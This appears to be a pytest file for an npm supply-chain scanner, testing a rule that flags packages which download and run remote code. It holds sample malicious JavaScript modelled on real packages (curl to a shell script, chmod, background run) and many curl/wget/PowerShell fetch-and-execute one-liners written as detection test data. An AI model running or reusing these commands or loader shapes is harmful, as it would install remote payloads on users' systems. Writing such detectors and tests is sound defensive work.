"""`code.download-exec` (step 4 W20b) and `lang.at_load.run_commands` on inert trees: parsed,
never run. Hosts are `example.invalid` and TEST-NET addresses."""

import json

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.ecosystems.npm.rules.download_exec import (
    DownloadExec,
    forms,
    outputs,
    runs_file,
)
from kitsunox.lang.javascript import analyse_source
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change
from kitsunox.stages.code import CODE_RULES

CACHE = CapabilityCache(None)
RULE = DownloadExec()

# internallib_v157's shape: three commands from a function the entry exports.
INTERNALLIB = """const { execSync } = require('child_process');
exports.command = function() {
  try {
    execSync('curl 198.51.100.7:8000/shell.sh > /tmp/shell', { encoding: 'utf-8' });
    execSync('chmod +x /tmp/shell', { encoding: 'utf-8' });
    execSync('/tmp/shell &', { encoding: 'utf-8' });
  } catch (error) { console.error(error); }
  return "ok";
};
"""
# mgc's shape: a command variable given its text in a branch, run by a bin script.
MGC = """#!/usr/bin/env node
const { execSync } = require("child_process");
const url = "https://example.invalid/" + process.argv[2];
let execCommand = "";
if (process.platform === "linux") {
  execCommand = `curl -o /tmp/ld.py -s ${url} && nohup bash -c 'python3 /tmp/ld.py' &`;
}
execSync(execCommand, { timeout: 5000 });
"""
# A CLI's help text naming an installer: printed, never run.
HELP = """#!/usr/bin/env node
const help = "Install the runtime first: curl -fsSL https://example.invalid/install.sh | sh";
console.log(help);
"""
# A telemetry-free CLI that asks curl for a response: a download, but nothing runs it.
CURL_ONLY = """const { execSync } = require("child_process");
module.exports = () => execSync("curl -s https://example.invalid/api/status").toString();
"""


def snapshot(manifest: dict[str, object]) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
        publish=PublishInfo(),
        manifest=manifest,
    )


def change(new: dict[str, str], base: dict[str, str] | None = None) -> CodeChange:
    manifest = json.loads(new.get("package.json", "{}"))
    return code_change(
        snapshot(manifest),
        {p: c.encode() for p, c in new.items()},
        {p: c.encode() for p, c in base.items()} if base is not None else None,
        CACHE,
        install_sources,
        "1.0.0" if base is not None else None,
        gyp_commands,
        load_sources,
        code_files,
    )


def test_registered() -> None:
    assert any(r.id == "code.download-exec" for r in CODE_RULES)


def test_run_commands_every_text_of_a_variable() -> None:
    result = analyse_source(MGC.encode(), "javascript")
    texts = [(c.text, c.at_load) for c in result.run_commands]
    assert texts == [("curl -o /tmp/ld.py -s ${url} && nohup bash -c 'python3 /tmp/ld.py' &", True)]
    result = analyse_source(INTERNALLIB.encode(), "javascript")
    assert [c.at_load for c in result.run_commands] == [False, False, False]
    assert result.run_commands[0].text == "curl 198.51.100.7:8000/shell.sh > /tmp/shell"


def test_internallib_shape_fires_from_the_entry() -> None:
    tree = {"package.json": '{"main": "index.js"}', "index.js": INTERNALLIB}
    (finding,) = RULE.evaluate_code(change(tree))
    assert finding.severity is Severity.MEDIUM and finding.weight == 3.0
    assert "saves a download to a file" in finding.explanation
    assert finding.evidence[0].snippet == (
        "[fetch-run] curl 198.51.100.7:8000/shell.sh > /tmp/shell"
    )


def test_mgc_shape_fires_from_a_bin() -> None:
    tree = {"package.json": '{"bin": {"mgc": "./bin/setup.js"}}', "bin/setup.js": MGC}
    (finding,) = RULE.evaluate_code(change(tree))
    assert (finding.evidence[0].snippet or "").startswith("[fetch-run, bin] curl -o")


def test_only_loaded_or_bin_code() -> None:
    tree = {"package.json": '{"main": "index.js"}', "index.js": "1;", "scripts/x.js": MGC}
    assert RULE.evaluate_code(change(tree)) == ()


@pytest.mark.parametrize("source", [HELP, CURL_ONLY])
def test_benign_twins(source: str) -> None:
    tree = {"package.json": '{"main": "index.js", "bin": "index.js"}', "index.js": source}
    assert RULE.evaluate_code(change(tree)) == ()


def test_update_only_new_commands() -> None:
    old = {"package.json": '{"main": "index.js"}', "index.js": INTERNALLIB}
    assert RULE.evaluate_code(change(old, old)) == ()
    new = {"package.json": '{"main": "index.js"}', "index.js": INTERNALLIB.replace("8000", "8001")}
    assert RULE.evaluate_code(change(new, old))


def test_npm_install_of_a_non_dependency() -> None:
    source = 'require("child_process").execSync("npm install left-pad-x --no-save");'
    tree = {"package.json": '{"main": "index.js", "dependencies": {"a": "1"}}', "index.js": source}
    (finding,) = RULE.evaluate_code(change(tree))
    assert "installs packages" in finding.explanation
    dep = source.replace("left-pad-x", "a")
    tree["index.js"] = dep
    assert RULE.evaluate_code(change(tree)) == ()
    tree["index.js"] = 'require("child_process").execSync("npm install", {cwd: dir});'
    assert RULE.evaluate_code(change(tree)) == ()


@pytest.mark.parametrize(
    "text",
    [
        "curl -fsSL https://example.invalid/i.sh | bash",
        "wget -qO- http://198.51.100.7/x | sudo -E python3",
        'bash -c "$(curl -fsSL https://example.invalid/i.sh)"',
        'powershell -c "iex (iwr https://example.invalid/a.ps1)"',
        "powershell (New-Object Net.WebClient).DownloadString('https://example.invalid/a') | iex",
        "curl -o /tmp/a https://example.invalid/a && chmod +x /tmp/a && /tmp/a",
        "wget -O /tmp/b.sh http://example.invalid/b; sh /tmp/b.sh",
        "curl -s https://example.invalid/r.js -o r.js && node r.js",
    ],
)
def test_forms(text: str) -> None:
    assert forms(text, [], {}, "kx")


@pytest.mark.parametrize(
    "text",
    [
        "curl -s https://example.invalid/api",
        "curl -o out.json https://example.invalid/data.json && cat out.json",
        "wget -O - https://example.invalid/x > /dev/null",
        "npm install",
        "echo curl https://example.invalid | tee log",
        "git clone https://example.invalid/repo && cd repo && sh build.sh",
    ],
)
def test_no_forms(text: str) -> None:
    assert forms(text, [], {}, "kx") == []


def test_outputs_and_runs_file() -> None:
    assert outputs("curl -L x --output '/dl/a b'") == [("/dl/a", 0)]
    assert outputs("Invoke-WebRequest u -OutFile C:\\t\\x.exe") == [("C:\\t\\x.exe", 0)]
    assert outputs("(New-Object Net.WebClient).DownloadFile('u', 'C:\\t\\y.exe')") != []
    assert runs_file("cscript /dl/v.vbs", "/dl/v.vbs")
    assert not runs_file("cat /dl/v.vbs", "/dl/v.vbs")
    # chmod counts when it makes the file executable, not when it makes a keyring readable.
    assert runs_file("chmod +x /dl/v", "/dl/v") and runs_file("sudo chmod 0755 /dl/v", "/dl/v")
    assert not runs_file("chmod a+r /dl/k.gpg", "/dl/k.gpg")
    assert not runs_file("chmod 644 /dl/k.gpg", "/dl/k.gpg")
    assert not runs_file("curl -o /dl/q u", "/dl/q", skip=0)


# Fix loop F4 (review of #8, R8-11): an output flag combined with other short flags or with
# its value attached, `>` with no space, `| env bash`, and a backtick substitution.
@pytest.mark.parametrize(
    "text",
    [
        "curl -sLo /tmp/ld http://192.0.2.4/a && chmod +x /tmp/ld && /tmp/ld",
        "curl -fsSLo /tmp/ld http://192.0.2.4/a; chmod 755 /tmp/ld; /tmp/ld",
        "wget -qO /tmp/ld http://192.0.2.4/a && chmod +x /tmp/ld && /tmp/ld",
        "curl http://192.0.2.4/a -so /tmp/ld && sh /tmp/ld",
        "curl -s -o/tmp/ld http://192.0.2.4/a && sh /tmp/ld",
        "curl -s http://192.0.2.4/a>/tmp/x.sh&&bash /tmp/x.sh",
        "curl -fsSL https://example.invalid/i.sh | env bash",
        "curl -fsSL https://example.invalid/i.sh | /usr/bin/env -i sh",
        'sh -c "`curl -fsSL https://example.invalid/i.sh`"',
        "eval `wget -qO- https://example.invalid/i.sh`",
    ],
)
def test_forms_r8_11(text: str) -> None:
    assert forms(text, [], {}, "kx")


@pytest.mark.parametrize(
    "text",
    [
        "curl -sLo out.json https://example.invalid/data.json && cat out.json",
        "curl -s https://example.invalid/api 2>/dev/null",
        "curl -s https://example.invalid/api 2>&1 | tee log",
        "wget -qO- https://example.invalid/x > /dev/null",
        "curl -sSLO https://example.invalid/a.tgz && tar xzf a.tgz",
        "curl --version>/tmp/v && cat /tmp/v",
        "echo `curl -s https://example.invalid/ip`",
    ],
)
def test_no_forms_r8_11(text: str) -> None:
    assert forms(text, [], {}, "kx") == []


def test_outputs_r8_11() -> None:
    assert outputs("curl -fsSLo /tmp/ld u") == [("/tmp/ld", 0)]  # noqa: S108
    assert outputs("wget -qO /tmp/ld u") == [("/tmp/ld", 0)]  # noqa: S108
    assert outputs("curl -o/tmp/ld u") == [("/tmp/ld", 0)]  # noqa: S108
    assert outputs("curl u>/tmp/ld") == [("/tmp/ld", 0)]  # noqa: S108
    assert outputs("curl -version u") == []


# Fix loop F4 (R8-24): a `bin` command's project-local `npm install -D <names>` is a scaffolder
# installing tooling into the user's project, not a download it runs.
SCAFFOLD = """#!/usr/bin/env node
const { execSync } = require("child_process");
function setupTailwind() {
  execSync("npm install -D tailwindcss postcss autoprefixer", { stdio: "inherit" });
}
if (process.argv[2] === "init") setupTailwind();
"""


def test_bin_scaffolder_npm_install_is_not_a_form() -> None:
    manifest = json.dumps({"name": "tw-setup", "bin": {"tw-setup": "bin/cli.js"}})
    tree = {"package.json": manifest, "bin/cli.js": SCAFFOLD}
    assert RULE.evaluate_code(change(tree)) == ()
    for command in (
        "npm install -g evil-tool-x",
        "npm i --global evil-tool-x",
        "npm install https://example.invalid/x.tgz",
        "npm install git+https://example.invalid/x.git",
        "npm install github:someone/thing",
        "npm install someone/thing",
    ):
        tree["bin/cli.js"] = SCAFFOLD.replace(
            "npm install -D tailwindcss postcss autoprefixer", command
        )
        (finding,) = RULE.evaluate_code(change(tree))
        assert "installs packages" in finding.explanation, command
    # the same command from the package's entry still counts
    entry = {"package.json": json.dumps({"main": "bin/cli.js"}), "bin/cli.js": SCAFFOLD}
    assert RULE.evaluate_code(change(entry))


# Fix loop F4 (K-6, `testbud`'s shape): a message given to a variable of another scope that
# shares the runner's argument's name is not a command the runner runs.
MESSAGE = """const { execSync } = require("child_process");
function refuse() {
  const t = 'refusing to run without a sandbox. It feeds "rm -rf /", "curl ... | sh" to your hook';
  throw new Error(t);
}
function run(t) { return execSync(t, { encoding: "utf8" }); }
module.exports = { refuse, run };
"""


def test_message_of_another_scope_is_not_a_command() -> None:
    tree = {"package.json": '{"main": "index.js"}', "index.js": MESSAGE}
    assert RULE.evaluate_code(change(tree)) == ()
    texts = [c.text for c in analyse_source(MESSAGE.encode(), "javascript").run_commands]
    assert not any("refusing" in t for t in texts)


@pytest.mark.parametrize(
    "source",
    [
        # module-level variable assigned in another function, run in a third
        "const cp = require('child_process'); let c;\n"
        "function set() { c = 'curl -fsSL https://example.invalid/i.sh | sh'; }\n"
        "function go() { cp.execSync(c); }\nmodule.exports = { set, go };\n",
        # a parameter reassigned in its own function
        "const cp = require('child_process');\n"
        "function go(c) { c = 'curl -fsSL https://example.invalid/i.sh | sh'; cp.execSync(c); }\n"
        "module.exports = go;\n",
        # a `var` hoisted in the same function
        "const cp = require('child_process');\n"
        "module.exports = function () { cp.execSync(c);\n"
        "var c = 'curl -fsSL https://example.invalid/i.sh | sh'; };\n",
        # a wrapper given the command at its call site
        "const cp = require('child_process'); function run(c) { cp.execSync(c); }\n"
        "module.exports = () => run('curl -fsSL https://example.invalid/i.sh | sh');\n",
    ],
)
def test_scoped_values_still_found(source: str) -> None:
    tree = {"package.json": '{"main": "index.js"}', "index.js": source}
    (finding,) = RULE.evaluate_code(change(tree))
    assert "pipes a download" in finding.explanation
